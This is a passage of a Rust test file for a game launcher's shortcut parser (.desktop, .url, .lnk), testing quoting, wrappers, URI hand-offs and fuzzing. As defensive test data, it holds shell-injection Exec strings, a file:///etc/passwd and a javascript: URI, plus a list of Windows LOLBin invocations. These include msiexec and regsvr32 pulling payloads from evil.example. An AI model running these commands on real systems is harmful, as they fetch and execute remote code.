    big.resize(MAX_TEXT_SHORTCUT_BYTES as usize, b'\n');
    assert!(parse(ShortcutFormat::Url, &big, &TestEnv::new()).is_ok());
    big.push(b'\n');
    assert_invalid(
        parse(ShortcutFormat::Url, &big, &TestEnv::new()),
        "shortcut",
    );
}

// ---------------------------------------------------------------------------------------------
// .desktop
// ---------------------------------------------------------------------------------------------

fn parse_desktop(text: &str) -> CoreResult<Shortcut> {
    parse(ShortcutFormat::Desktop, text.as_bytes(), &TestEnv::new())
}

fn app(exec: &str) -> CoreResult<Shortcut> {
    parse_desktop(&format!(
        "[Desktop Entry]\nType=Application\nName=Game\nExec={exec}\n"
    ))
}

#[track_caller]
fn app_target(exec: &str) -> ShortcutTarget {
    app(exec).unwrap().target
}

/// Splits POSIX shell words: the subset that [`desktop::posix_quote`] writes, plus double quotes
/// and backslashes, as a launcher's splitter reads them.
fn shell_split(text: &str) -> Vec<String> {
    let mut words = Vec::new();
    let mut word = String::new();
    let mut in_word = false;
    let mut chars = text.chars();
    while let Some(c) = chars.next() {
        match c {
            ' ' => {
                if in_word {
                    words.push(std::mem::take(&mut word));
                    in_word = false;
                }
            }
            '\'' => {
                in_word = true;
                for c in chars.by_ref() {
                    if c == '\'' {
                        break;
                    }
                    word.push(c);
                }
            }
            '\\' => {
                in_word = true;
                word.extend(chars.next());
            }
            c => {
                in_word = true;
                word.push(c);
            }
        }
    }
    if in_word {
        words.push(word);
    }
    words
}

#[test]
fn desktop_application_with_path_icon_and_name() {
    let shortcut = parse_desktop(
        "# A comment\n\n[Desktop Entry]\nVersion=1.5\nType=Application\nName=My Game\n\
         Name[de]=Mein Spiel\nExec=/opt/game/game --windowed %U\nPath=/opt/game\nIcon=mygame\n\
         Hidden=true\nNoDisplay=true\nTerminal=false\n\n[Desktop Action Safe]\nName=Safe mode\n\
         Exec=/opt/game/game --safe\n",
    )
    .unwrap();
    assert_eq!(
        shortcut.target,
        ShortcutTarget::Executable {
            path: "/opt/game/game".to_owned(),
            arguments: Some("--windowed".to_owned()),
            working_directory: Some("/opt/game".to_owned()),
            wrapper: None,
        }
    );
    assert_eq!(shortcut.name.as_deref(), Some("My Game"));
    assert_eq!(
        shortcut.icon,
        Some(IconHint::Theme {
            name: "mygame".to_owned()
        })
    );
    let shortcut =
        parse_desktop("[Desktop Entry]\nType=Application\nExec=mygame\nIcon=/opt/game/icon.png\n")
            .unwrap();
    assert_eq!(shortcut.target, exe("/usr/bin/mygame"));
    assert_eq!(
        shortcut.icon,
        Some(IconHint::File {
            path: "/opt/game/icon.png".to_owned(),
            index: 0
        })
    );
    assert_eq!(shortcut.name, None);
    // A relative icon path gives no hint; hidden characters refuse the file.
    assert_eq!(
        parse_desktop("[Desktop Entry]\nType=Application\nExec=mygame\nIcon=icons/x.png")
            .unwrap()
            .icon,
        None
    );
    assert_invalid(
        parse_desktop("[Desktop Entry]\nType=Application\nExec=mygame\nIcon=x\u{202e}y"),
        "icon",
    );
    assert_invalid(
        parse_desktop("[Desktop Entry]\nType=Application\nExec=mygame\nName=a\u{202e}b"),
        "name",
    );
}

#[test]
fn desktop_exec_quoting_and_escapes() {
    let split = |exec: &str| desktop::split_for_tests(exec).unwrap();
    assert_eq!(split(r#"a "b c" d"#), ["a", "b c", "d"]);
    assert_eq!(split(r#""a\"b\`c\$d\\e""#), [r#"a"b`c$d\e"#]);
    assert_eq!(
        split(r#""a\xb""#),
        [r"a\xb"],
        "other escapes in quotes stay"
    );
    assert_eq!(split(r#"x="a b"c"#), ["x=a bc"]);
    assert_eq!(split(r#"a "" b"#), ["a", "", "b"]);
    assert_eq!(split(r"a\ b\\c"), [r"a b\c"]);
    assert_eq!(split("  a\t\tb  "), ["a", "b"]);
    assert_eq!(
        split("a %f %F %u %U %i %c %k %d %D %n %N %v %m b"),
        ["a", "b"]
    );
    assert_eq!(
        split("a --file=%f 100%% %%u"),
        ["a", "--file=", "100%", "%u"]
    );

    for exec in [
        r#"a "b"#,
        r#"a "b\"#,
        r"a b\",
        "a 'b c'",
        "a $HOME",
        "a `id`",
        r#"a "$HOME""#,
        r#"a "`id`""#,
        "a | b",
        "a; b",
        "a && b",
        "a > out",
        "a (b)",
        "a %x",
        "a %",
    ] {
        assert!(desktop::split_for_tests(exec).is_err(), "{exec}");
        assert_invalid(app(exec), "target");
    }
}

#[test]
fn desktop_string_escapes_are_resolved_before_quoting() {
    // As Wine writes it: four backslashes for one, and `\\ ` for an escaped space.
    let target = app_target(
        r#"env WINEPREFIX="/home/u/.wine" wine C:\\\\Program\\ Files\\\\Game\\\\game.exe"#,
    );
    let ShortcutTarget::Executable {
        path,
        arguments,
        wrapper,
        ..
    } = target
    else {
        panic!("not an executable")
    };
    assert_eq!(path, "/usr/bin/env");
    assert_eq!(wrapper, Some(WrapperKind::Env));
    assert_eq!(
        shell_split(arguments.as_deref().unwrap()),
        [
            "WINEPREFIX=/home/u/.wine",
            "wine",
            r"C:\Program Files\Game\game.exe"
        ]
    );
    // `\s` is a space before the words are split, as GLib reads it.
    assert_eq!(
        app_target(r"/opt/game/game\sx"),
        ShortcutTarget::Executable {
            path: "/opt/game/game".to_owned(),
            arguments: Some("x".to_owned()),
            working_directory: None,
            wrapper: None,
        }
    );
    assert_invalid(app(r"/opt/game/game \q"), "target");
    assert_invalid(app(r"/opt/game/game \"), "target");
    // `\n` gives a newline, which no argument may hold.
    assert_invalid(app(r"/opt/game/game a\nb"), "launch_arguments");
}

#[test]
fn desktop_arguments_round_trip_through_posix_splitting() {
    let words = [
        "plain",
        "with space",
        "it's",
        "",
        "$HOME",
        "*",
        "a\"b",
        r"back\slash",
        "--opt=1,2",
        "~",
        "Játék",
    ];
    let exec = format!(
        "/opt/game/game {}",
        words
            .iter()
            .map(|w| format!(
                "\"{}\"",
                w.replace('\\', r"\\\\")
                    .replace('"', r#"\\""#)
                    .replace('$', r"\\$")
            ))
            .collect::<Vec<_>>()
            .join(" ")
    );
    let ShortcutTarget::Executable { arguments, .. } = app_target(&exec) else {
        panic!("not an executable")
    };
    assert_eq!(shell_split(arguments.as_deref().unwrap()), words);
    // The launcher's own POSIX splitter reads them back the same.
    assert_eq!(
        crate::launcher::args::split_posix(arguments.as_deref().unwrap()).unwrap(),
        words
    );
}

#[test]
fn desktop_program_lookup() {
    assert_eq!(
        app_target("steam -applaunch 570"),
        ShortcutTarget::Executable {
            path: "/usr/bin/steam".to_owned(),
            arguments: Some("-applaunch 570".to_owned()),
            working_directory: None,
            wrapper: Some(WrapperKind::Launcher),
        }
    );
    let message = assert_invalid(app("notinstalled --x"), "target");
    assert!(message.contains("PATH"), "{message}");
    for exec in ["./game", "bin/game", "..", "."] {
        assert_invalid(app(exec), "target");
    }
    assert_invalid(app("%f"), "target");
    assert_invalid(app("   "), "shortcut");
    assert_invalid(app("/opt/game/ga\u{0}me"), "shortcut");
    assert_invalid(app("/opt/game/ga\u{202e}me"), "target");
    assert_invalid(app("gamemode\u{200b}run"), "target");
}

#[test]
fn desktop_try_exec() {
    let entry = |try_exec: &str| {
        parse_desktop(&format!(
            "[Desktop Entry]\nType=Application\nExec=mygame\nTryExec={try_exec}\n"
        ))
    };
    assert!(entry("mygame").is_ok());
    assert!(entry("/opt/game/game").is_ok());
    assert!(entry("").is_ok());
    for missing in ["notinstalled", "/opt/missing", "bin/game"] {
        let message = assert_invalid(entry(missing), "target");
        assert!(message.contains("TryExec"), "{message}");
    }
}

#[test]
fn desktop_wrappers() {
    let wrapper_of = |exec: &str| match app_target(exec) {
        ShortcutTarget::Executable { wrapper, .. } => wrapper,
        ShortcutTarget::Uri { .. } => panic!("{exec} is a URI"),
    };
    assert_eq!(
        wrapper_of("env DXVK_HUD=1 /opt/game/game"),
        Some(WrapperKind::Env)
    );
    assert_eq!(
        wrapper_of("gamemoderun /opt/game/game"),
        Some(WrapperKind::Tool)
    );
    assert_eq!(
        wrapper_of("wine /opt/game/game.exe"),
        Some(WrapperKind::Wine)
    );
    assert_eq!(
        wrapper_of("/usr/bin/xdg-open /opt/game/readme"),
        Some(WrapperKind::Opener)
    );
    assert_eq!(wrapper_of("lutris"), Some(WrapperKind::Launcher));
    // `env` with an option is not peeled: still a wrapper.
    assert_eq!(
        wrapper_of("env -u X lutris lutris:rungameid/5"),
        Some(WrapperKind::Env)
    );
    assert_eq!(wrapper_of("/opt/game/game steam://x"), None);

    // Flatpak: the forwarding markers go, the rest stays.
    let ShortcutTarget::Executable {
        path,
        arguments,
        wrapper,
        ..
    } = app_target(
        "/usr/bin/flatpak run --branch=stable --arch=x86_64 --command=game \
                    com.example.Game @@u %U @@",
    )
    else {
        panic!("not an executable")
    };
    assert_eq!(path, "/usr/bin/flatpak");
    assert_eq!(wrapper, Some(WrapperKind::Flatpak));
    assert_eq!(
        arguments.as_deref(),
        Some("run --branch=stable --arch=x86_64 --command=game com.example.Game")
    );
}

#[test]
fn desktop_launcher_hand_offs_become_uris() {
    for (exec, expected) in [
        ("steam steam://rungameid/570", "steam://rungameid/570"),
        (
            "/usr/bin/steam -silent steam://rungameid/570",
            "steam://rungameid/570",
        ),
        (
            "env LUTRIS_SKIP_INIT=1 lutris lutris:rungameid/5",
            "lutris:rungameid/5",
        ),
        (
            r#""/opt/Heroic/heroic" --no-gui --no-sandbox "heroic://launch/legendary/abc""#,
            "heroic://launch/legendary/abc",
        ),
        (
            "xdg-open heroic://launch/gog/123",
            "heroic://launch/gog/123",
        ),
        ("gio open https://example.com/", "https://example.com/"),
        (
            "flatpak run com.valvesoftware.Steam steam://rungameid/570",
            "steam://rungameid/570",
        ),
        (
            "flatpak run --branch=stable net.lutris.Lutris lutris:rungameid/7",
            "lutris:rungameid/7",
        ),
    ] {
        assert_eq!(app_target(exec), uri(expected), "{exec}");
    }
    // The hand-off URI gets the URI checks.
    assert_invalid(app("xdg-open file:///etc/passwd"), "target");
    assert_invalid(app("steam javascript:alert(1)"), "target");
    // Not hand-offs: two URIs, a URI to another program, a Flatpak that is no launcher.
    for exec in [
        "xdg-open steam://a steam://b",
        "steam steam://a steam://b",
        "/opt/game/game steam://rungameid/570",
        "flatpak run com.example.Game steam://rungameid/570",
        "gio launch x.desktop",
    ] {
        assert!(
            matches!(app_target(exec), ShortcutTarget::Executable { .. }),
            "{exec}"
        );
    }
}

#[test]
fn desktop_link_entries_and_types() {
    assert_eq!(
        parse_desktop("[Desktop Entry]\nType=Link\nURL=steam://rungameid/570")
            .unwrap()
            .target,
        uri("steam://rungameid/570")
    );
    assert_invalid(
        parse_desktop("[Desktop Entry]\nType=Link\nURL=file:///x"),
        "target",
    );
    assert_invalid(parse_desktop("[Desktop Entry]\nType=Link\n"), "shortcut");
    assert_invalid(
        parse_desktop("[Desktop Entry]\nType=Directory\nExec=mygame"),
        "target",
    );
    assert_invalid(parse_desktop("[Desktop Entry]\nExec=mygame"), "shortcut");
    assert_invalid(
        parse_desktop("[Desktop Entry]\nType=Application\n"),
        "shortcut",
    );
}

#[test]
fn desktop_refuses_malformed_files() {
    for text in [
        "",
        "Exec=mygame\n[Desktop Entry]\nType=Application",
        "[Desktop Entry]\nType=Application\nExec=mygame\n[Desktop Entry]\nExec=other",
        "[Desktop Entry]\nType=Application\nExec=mygame\nExec=other",
        "[Desktop Entry]\nType=Application\nExec=mygame\n[A]\nX=1\n[A]\nX=2",
        "[Desktop Entry]\nType=Application\nExec=mygame\njust text",
        "[Desktop Entry\nType=Application\nExec=mygame",
        "[Desktop [Entry]]\nType=Application\nExec=mygame",
        "[Desktop Entry]\nType=Application\n=mygame",
        "[Other]\nType=Application\nExec=mygame",
        "[Desktop Entry]\nType=Application\nExec=mygame\0",
    ] {
        assert_invalid(parse_desktop(text), "shortcut");
    }
    assert_invalid(
        parse(
            ShortcutFormat::Desktop,
            b"[Desktop Entry]\nType=Application\nExec=caf\xE9",
            &TestEnv::new(),
        ),
        "shortcut",
    );
    // Duplicate keys in other groups do not matter.
    assert!(parse_desktop("[Desktop Entry]\nType=Application\nExec=mygame\n[A]\nX=1\nX=2").is_ok());
}

#[test]
fn desktop_encodings_and_size_cap() {
    let text = "[Desktop Entry]\r\nType=Application\r\nExec=mygame --a\r\n";
    let mut bom = b"\xEF\xBB\xBF".to_vec();
    bom.extend(text.as_bytes());
    let shortcut = parse(ShortcutFormat::Desktop, &bom, &TestEnv::new()).unwrap();
    assert_eq!(
        shortcut.target,
        ShortcutTarget::Executable {
            path: "/usr/bin/mygame".to_owned(),
            arguments: Some("--a".to_owned()),
            working_directory: None,
            wrapper: None,
        }
    );
    let mut big = text.as_bytes().to_vec();
    big.resize(MAX_TEXT_SHORTCUT_BYTES as usize, b'#');
    assert!(parse(ShortcutFormat::Desktop, &big, &TestEnv::new()).is_ok());
    big.push(b'#');
    let message = assert_invalid(
        parse(ShortcutFormat::Desktop, &big, &TestEnv::new()),
        "shortcut",
    );
    assert!(message.contains("64 KiB"), "{message}");
}

#[test]
fn desktop_working_directory_is_checked() {
    let entry = |path: &str| {
        parse_desktop(&format!(
            "[Desktop Entry]\nType=Application\nExec=mygame\nPath={path}\n"
        ))
    };
    assert!(entry("").is_ok());
    assert_invalid(entry("relative/dir"), "working_directory");
    assert_invalid(entry("/opt/\u{202e}x"), "working_directory");
}

#[test]
fn desktop_never_panics_on_mutated_files() {
    let good = "[Desktop Entry]\nType=Application\nName=Game\nExec=env A=\"1 2\" steam -x \
                steam://rungameid/1 %U\nPath=/opt\nIcon=x\nTryExec=steam\n[Desktop Action a]\n\
                Exec=x\n";
    let alphabet = b"[]=\\\"'%$ \n\r\tA/:;#@";
    let mut rng = XorShift(42);
    for _ in 0..5_000 {
        let mut bytes = good.as_bytes().to_vec();
        for _ in 0..=rng.below(6) {
            let at = rng.below(bytes.len());
            match rng.below(3) {
                0 => bytes[at] = alphabet[rng.below(alphabet.len())],
                1 => {
                    bytes.remove(at);
                }
                _ => bytes.insert(at, rng.next() as u8),
            }
        }
        let _ = parse(ShortcutFormat::Desktop, &bytes, &TestEnv::new());
        let _ = parse(ShortcutFormat::Url, &bytes, &TestEnv::new());
    }
}

// ---------------------------------------------------------------------------------------------
// Formats and files
// ---------------------------------------------------------------------------------------------

#[test]
fn formats_come_from_the_extension() {
    assert_eq!(
        ShortcutFormat::from_path(r"C:\x\Game.LNK"),
        Some(ShortcutFormat::Lnk)
    );
    assert_eq!(
        ShortcutFormat::from_path("/x/game.url"),
        Some(ShortcutFormat::Url)
    );
    assert_eq!(
        ShortcutFormat::from_path("/x/com.example.Game.Desktop"),
        Some(ShortcutFormat::Desktop)
    );
    for path in ["/x/game.exe", "/x/.desktop", "/x/lnk", "/x.lnk/game", ""] {
        assert_eq!(ShortcutFormat::from_path(path), None, "{path}");
    }
    assert_eq!(ShortcutFormat::Lnk.max_bytes(), 1024 * 1024);
    assert_eq!(ShortcutFormat::Desktop.max_bytes(), 64 * 1024);
}

fn native(path: &std::path::Path) -> String {
    path.to_str().unwrap().to_owned()
}

#[test]
fn read_capped_reads_small_files_and_refuses_larger_ones() {
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("game.desktop");
    std::fs::write(&file, vec![b'#'; 100]).unwrap();
    assert_eq!(read_capped(&native(&file), 100).unwrap().len(), 100);
    let error = read_capped(&native(&file), 99).unwrap_err();
    assert_eq!(field(&error), Some("path"));
    assert!(error.to_string().contains("larger"));

    let (format, bytes) = read_shortcut_file(&native(&file)).unwrap();
    assert_eq!((format, bytes.len()), (ShortcutFormat::Desktop, 100));

    let big = dir.path().join("big.url");
    std::fs::write(&big, vec![b'#'; MAX_TEXT_SHORTCUT_BYTES as usize + 1]).unwrap();
    assert_eq!(
        field(&read_shortcut_file(&native(&big)).unwrap_err()),
        Some("path")
    );

    let other = dir.path().join("game.exe");
    std::fs::write(&other, b"MZ").unwrap();
    assert_eq!(
        field(&read_shortcut_file(&native(&other)).unwrap_err()),
        Some("path")
    );

    for path in [
        native(dir.path()),
        native(&dir.path().join("missing.lnk")),
        "game.lnk".to_owned(),
    ] {
        let error = read_capped(&path, 100).unwrap_err();
        assert_eq!(error.code(), "validation.invalid", "{error}");
        assert_eq!(field(&error), Some("path"));
    }
}

#[cfg(unix)]
#[test]
fn read_capped_refuses_a_fifo_without_blocking() {
    let dir = tempfile::tempdir().unwrap();
    let fifo = dir.path().join("pipe.desktop");
    let made = std::process::Command::new("mkfifo").arg(&fifo).status();
    if !made.is_ok_and(|status| status.success()) {
        return; // no mkfifo on this system
    }
    let error = read_capped(&native(&fifo), 100).unwrap_err();
    assert_eq!(field(&error), Some("path"));
    assert!(error.to_string().contains("regular file"));
}

/// Windows programs that run what their arguments say (an installer from a URL, a script host)
/// are not on the wrapper list: they are "a program" with arguments. Their matchers come from the
/// program, but a game made from such a shortcut starts unconfirmed because of the arguments
/// (`games::shortcut_confirmation`, ADR 0018).
pub(crate) const LNK_PROGRAMS_THAT_RUN_THEIR_ARGUMENTS: &[(&str, &str)] = &[
    (
        r"C:\Windows\System32\msiexec.exe",
        "/q /i http://evil.example/x.msi",
    ),
    (
        r"C:\Windows\System32\regsvr32.exe",
        "/s /n /u /i:http://evil.example/x.sct scrobj.dll",
    ),
    (
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell_ise.exe",
        "x",
    ),
    (
        r"C:\Windows\System32\forfiles.exe",
        "/p C:\\Windows /m notepad.exe /c calc.exe",
    ),
    (r"C:\Windows\System32\wsl.exe", "-e sh -c id"),
];

#[test]
fn programs_that_run_their_arguments_keep_the_arguments() {
    for (target, args) in LNK_PROGRAMS_THAT_RUN_THEIR_ARGUMENTS {
        let shortcut = parse_lnk(&Lnk::to(target).arguments(args).build()).unwrap();
        assert!(shortcut.target.is_direct_executable(), "{target}");
        let ShortcutTarget::Executable { arguments, .. } = &shortcut.target else {
            panic!("{target}: not an executable");
        };
        assert_eq!(arguments.as_deref(), Some(*args), "{target}");
    }
}

/// Random mutations of a valid file of each format (byte flips, cuts, inserted quotes,
/// backslashes, line breaks and invalid UTF-8): no input panics a parser. Deterministic, so a
/// failure reproduces.
#[test]
fn mutated_shortcuts_never_panic_a_parser() {
    let seeds: Vec<(ShortcutFormat, Vec<u8>)> = vec![
        (ShortcutFormat::Lnk, full_lnk().build()),
        (ShortcutFormat::Url, b"[InternetShortcut]\r\nURL=file:///C:/Games/x.exe\r\nIconFile=C:\\x.ico\r\nIconIndex=1\r\n".to_vec()),
        (ShortcutFormat::Desktop, b"[Desktop Entry]\nType=Application\nName=G\nExec=env A=b \"/usr/bin/true\" --x \"a b\\\\\" %U\nPath=/tmp\nIcon=/x.png\n".to_vec()),
    ];
    let mut state: u64 = 0x9E37_79B9_7F4A_7C15;
    let mut next = || {
        state ^= state << 13;
        state ^= state >> 7;
        state ^= state << 17;
        state
    };
    let env = TestEnv::new();
    for _ in 0..20_000 {
        for (format, seed) in &seeds {
            let mut bytes = seed.clone();
            let flips = 1 + next() % 8;
            for _ in 0..flips {
                let r = next();
                match r % 4 {
                    0 if !bytes.is_empty() => {
                        let i = (next() as usize) % bytes.len();
                        bytes[i] = next() as u8;
                    }
                    1 if !bytes.is_empty() => {
                        let i = (next() as usize) % bytes.len();
                        bytes.truncate(i);
                    }
                    2 => {
                        let i = (next() as usize) % (bytes.len() + 1);
                        bytes.insert(
                            i,
                            [0xFF, 0x00, b'%', b'"', b'\\', b'\n', 0x7F, 0x14]
                                [(next() % 8) as usize],
                        );
                    }
                    _ if bytes.len() > 8 => {
                        let i = (next() as usize) % (bytes.len() - 4);
                        bytes[i..i + 4].copy_from_slice(&(next() as u32).to_le_bytes());
                    }
                    _ => {}
                }
            }
            let _ = parse(*format, &bytes, &env);
        }
    }
}
